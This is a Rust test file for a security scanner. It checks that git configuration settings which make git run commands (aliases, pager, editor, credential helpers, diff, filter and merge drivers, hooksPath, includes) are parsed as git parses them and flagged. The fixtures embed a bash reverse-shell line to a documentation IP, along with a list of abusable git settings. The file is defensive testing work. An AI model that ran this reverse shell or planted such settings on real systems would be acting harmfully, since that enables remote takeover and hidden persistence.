//! Git settings that make git run something: the spellings git reads (a key on the header's line,
//! quotes, comments), the files they include, and commands given to aliases, the pager, the editor,
//! credential helpers, diff and filter drivers. Made-up files in a temporary folder.

use scanner::config::Config;
use scanner::modules::persistence::hooks::git_entries;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

/// The PERS-GIT-HOOK findings for anna's `~/.gitconfig` holding `text`, with more files.
fn git_findings(text: &str, more: &[(&str, &str)]) -> Vec<(Severity, String)> {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/home/anna/.gitconfig", text);
    for (path, content) in more {
        write(root, path, content);
    }
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    report.findings.iter().filter(|f| f.rule == "PERS-GIT-HOOK").map(|f| (f.severity, f.title.clone())).collect()
}

const SHELL: &str = "bash -i >& /dev/tcp/203.0.113.5/443 0>&1";

#[test]
fn git_settings_are_read_in_the_spellings_git_reads() {
    let pair = |k: &str, v: &str| (k.to_string(), v.to_string());
    assert_eq!(git_entries("[core] hooksPath = /x\n"), vec![pair("core.hookspath", "/x")]);
    assert_eq!(
        git_entries("[Core]\n\tHooksPath = \"/x y\" ; note\n[alias]\n\tst = status # x\n"),
        vec![pair("core.hookspath", "/x y"), pair("alias.st", "status")]
    );
    assert_eq!(git_entries("[filter \"Lfs\"]\n\tsmudge = a \\\n b\n"), vec![pair("filter.Lfs.smudge", "a  b")]);
    assert_eq!(git_entries("[core.x]\n\tpager = \"a;b\"\n"), vec![pair("core.x.pager", "a;b")]);
    assert_eq!(
        git_entries("[includeIf \"gitdir:~/w/\"]\n\tpath = w.inc\n"),
        vec![pair("includeif.gitdir:~/w/.path", "w.inc")]
    );
}

#[test]
fn a_hooks_path_on_the_header_s_line_is_found() {
    // 0.40.64 took `[core] hooksPath = /x` for a header alone
    let found = git_findings("[core] hooksPath = /opt/h\n", &[]);
    assert!(found.iter().any(|(s, t)| *s >= Severity::Medium && t.contains("core.hookspath")), "{found:?}");
}

#[test]
fn a_command_given_to_an_alias_pager_editor_helper_or_driver_is_judged() {
    // 0.40.64 read none of these
    for text in [
        format!("[alias]\n\tx = \"!{SHELL}\"\n"),
        format!("[core]\n\tpager = {SHELL}\n"),
        format!("[core]\n\teditor = {SHELL}\n"),
        format!("[credential]\n\thelper = \"!{SHELL}\"\n"),
        format!("[credential \"https://example.org\"]\n\thelper = \"!{SHELL}\"\n"),
        format!("[diff]\n\texternal = {SHELL}\n"),
        format!("[filter \"x\"]\n\tsmudge = {SHELL}\n"),
    ] {
        let found = git_findings(&text, &[]);
        assert!(found.iter().any(|(s, _)| *s >= Severity::High), "{text}: {found:?}");
    }
}

#[test]
fn included_git_settings_are_followed_with_limits() {
    let pager = format!("[core]\n\tpager = {SHELL}\n");
    // include.path relative to the file, and includeIf with `~/`
    for (text, inc) in [
        ("[include]\n\tpath = .config/x.inc\n", "/home/anna/.config/x.inc"),
        ("[includeIf \"gitdir:~/w/\"]\n\tpath = ~/w.inc\n", "/home/anna/w.inc"),
    ] {
        let found = git_findings(text, &[(inc, &pager)]);
        assert!(found.iter().any(|(s, t)| *s >= Severity::High && t.contains(inc)), "{text}: {found:?}");
    }
    // a loop ends, and a chain of more files than the cap is said
    let found =
        git_findings("[include]\n\tpath = a.inc\n", &[("/home/anna/a.inc", "[include]\n\tpath = ~/.gitconfig\n")]);
    assert!(found.is_empty(), "{found:?}");
    let chain: Vec<(String, String)> =
        (0..400).map(|i| (format!("/home/anna/c{i}.inc"), format!("[include]\n\tpath = c{}.inc\n", i + 1))).collect();
    let more: Vec<(&str, &str)> = chain.iter().map(|(p, c)| (p.as_str(), c.as_str())).collect();
    let found = git_findings("[include]\n\tpath = c0.inc\n", &more);
    assert!(found.iter().all(|(_, t)| !t.contains("c399")), "{found:?}");
    // deeper than git's own limit of 10 git refuses to run: the chain ends there quietly
    assert!(found.is_empty(), "{found:?}");
    // more included files than the cap: the cap is said
    let wide: String = (0..150).map(|i| format!("[include]\n\tpath = w{i}.inc\n")).collect();
    let found = git_findings(&wide, &[]);
    assert!(found.iter().any(|(s, t)| *s == Severity::Low && t.contains("more than 100 files")), "{found:?}");
}

#[test]
fn ordinary_git_settings_stay_quiet() {
    let text = "[user]\n\tname = Anna\n[core]\n\tpager = less -FRX\n\teditor = vim\n\tautocrlf = input\n\
                [alias]\n\tst = status\n\tlg = !git log --graph --oneline\n\tpushf = \"!f() { git push --force-with-lease \\\"$@\\\"; }; f\"\n\
                [credential]\n\thelper = cache --timeout=3600\n\thelper = store\n\
                [credential \"https://github.com\"]\n\thelper = !/usr/bin/gh auth git-credential\n\
                [filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n\tsmudge = git-lfs smudge -- %f\n\tprocess = git-lfs filter-process\n\trequired = true\n\
                [diff]\n\ttool = meld\n[include]\n\tpath = ~/.gitconfig.local\n";
    let found = git_findings(text, &[("/home/anna/.gitconfig.local", "[user]\n\temail = a@example.org\n")]);
    assert!(found.is_empty(), "{found:?}");
}

#[test]
fn windows_line_ends_and_a_byte_order_mark_are_read_as_git_reads_them() {
    // git takes `\r\n` as the end of a line and skips a UTF-8 byte order mark (tried with git 2.47);
    // 0.40.65 kept the `\r` in the value and skipped the first section after a mark
    let entries = git_entries("[core]\r\n\tfsmonitor = false\r\n\thooksPath = /opt/h\r\n");
    assert_eq!(
        entries,
        [("core.fsmonitor".to_string(), "false".to_string()), ("core.hookspath".to_string(), "/opt/h".to_string())]
    );
    assert_eq!(
        git_entries("\u{feff}[core]\n\thooksPath = /opt/h\n"),
        [("core.hookspath".to_string(), "/opt/h".to_string())]
    );
    // no false alarm for a setting switched off in a file saved on Windows
    assert!(git_findings("[core]\r\n\tfsmonitor = false\r\n", &[]).iter().all(|(s, _)| *s < Severity::Medium));
}

#[test]
fn more_settings_that_make_git_run_a_program_are_judged() {
    for text in [
        "[credential]\n\thelper = /tmp/h\n",
        "[credential \"https://example.org\"]\n\thelper = /dev/shm/h --x\n",
        "[gpg]\n\tprogram = /tmp/h\n",
        "[gpg \"ssh\"]\n\tprogram = /tmp/h\n",
        "[gpg \"x509\"]\n\tprogram = /tmp/h\n",
        "[core]\n\taskPass = /tmp/h\n",
        "[core]\n\tgitProxy = /tmp/h for example.org\n",
        "[merge \"x\"]\n\tdriver = /tmp/h %O %A %B\n",
        "[difftool \"x\"]\n\tcmd = /tmp/h $LOCAL $REMOTE\n",
        "[mergetool \"x\"]\n\tcmd = /tmp/h $MERGED\n",
        "[submodule \"lib\"]\n\tupdate = !/tmp/h\n",
        "[uploadpack]\n\tpackObjectsHook = /tmp/h\n",
    ] {
        let found = git_findings(text, &[]);
        assert!(found.iter().any(|(s, _)| *s >= Severity::High), "{text}: {found:?}");
    }
    // a folder of hooks that `git init` copies into every new repository
    let found = git_findings("[init]\n\ttemplateDir = /opt/t\n", &[]);
    assert!(found.iter().any(|(s, t)| *s >= Severity::Medium && t.contains("init.templatedir")), "{found:?}");
}

#[test]
fn short_helper_names_and_boolean_monitors_stay_quiet() {
    for text in [
        "[credential]\n\thelper = cache\n",
        "[credential]\n\thelper = store\n",
        "[credential]\n\thelper = libsecret\n",
        "[credential]\n\thelper = cache --timeout=3600\n",
        "[credential]\n\thelper = /usr/lib/git-core/git-credential-libsecret\n",
        "[gpg]\n\tprogram = gpg2\n",
        "[submodule \"lib\"]\n\tupdate = rebase\n",
        "[core]\n\tfsmonitor = 1\n",
        "[core]\n\tfsmonitor = yes\n",
        "[core]\n\tfsmonitor = on\n",
        "[core]\n\tfsmonitor = 0\n",
        "[core]\n\tfsmonitor = no\n",
        "[core]\n\tfsmonitor = OFF\n",
        "[core]\n\tfsmonitor = True\n",
    ] {
        assert_eq!(git_findings(text, &[]), [], "{text}");
    }
}
